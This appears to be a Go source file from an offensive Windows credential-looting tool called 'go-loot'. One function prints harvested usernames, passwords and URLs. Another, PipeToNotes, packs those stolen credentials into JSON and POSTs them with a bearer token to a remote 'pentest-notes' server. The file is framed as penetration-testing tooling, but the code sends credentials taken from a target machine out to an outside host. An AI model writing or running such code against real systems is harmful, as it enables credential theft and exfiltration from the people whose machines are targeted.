//go:build windows

package loot

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"time"
)

// PrintCredentials writes a formatted credential report to out.
func PrintCredentials(creds []Credential, out io.Writer) {
	if len(creds) == 0 {
		fmt.Fprintln(out, "[-] No credentials found.")
		return
	}
	fmt.Fprintf(out, "[+] Found %d credential(s):\n\n", len(creds))
	for i, c := range creds {
		fmt.Fprintf(out, "  [%d] Source:   %s\n", i+1, c.Source)
		if c.URL != "" {
			fmt.Fprintf(out, "      URL:      %s\n", c.URL)
		}
		if c.Username != "" {
			fmt.Fprintf(out, "      Username: %s\n", c.Username)
		}
		if c.Password != "" {
			fmt.Fprintf(out, "      Password: %s\n", c.Password)
		}
		if c.Note != "" {
			note := c.Note
			if len(note) > 200 {
				note = note[:200] + "..."
			}
			fmt.Fprintf(out, "      Note:     %s\n", note)
		}
		fmt.Fprintln(out)
	}
}

// PipeToNotes sends loot results to the pentest-notes /pipe endpoint.
func PipeToNotes(creds []Credential, notesURL, token, target string) error {
	if len(creds) == 0 {
		return nil
	}
	var sb strings.Builder
	for _, c := range creds {
		sb.WriteString(fmt.Sprintf("Source: %s\n", c.Source))
		if c.URL != "" {
			sb.WriteString(fmt.Sprintf("  URL:      %s\n", c.URL))
		}
		if c.Username != "" {
			sb.WriteString(fmt.Sprintf("  Username: %s\n", c.Username))
		}
		if c.Password != "" {
			sb.WriteString(fmt.Sprintf("  Password: %s\n", c.Password))
		}
		if c.Note != "" {
			sb.WriteString(fmt.Sprintf("  Note:     %s\n", c.Note))
		}
		sb.WriteString("\n")
	}
	payload := map[string]string{
		"target":  target,
		"tool":    "go-loot",
		"command": "go-loot.exe",
		"output":  sb.String(),
	}
	body, _ := json.Marshal(payload)
	client := &http.Client{Timeout: 15 * time.Second}
	req, err := http.NewRequest("POST", notesURL+"/pipe", bytes.NewReader(body))
	if err != nil {
		return fmt.Errorf("create request: %w", err)
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := client.Do(req)
	if err != nil {
		return fmt.Errorf("POST /pipe: %w", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		return fmt.Errorf("POST /pipe returned HTTP %d", resp.StatusCode)
	}
	fmt.Fprintf(os.Stderr, "[+] Results piped to pentest-notes (%s)\n", target)
	return nil
}
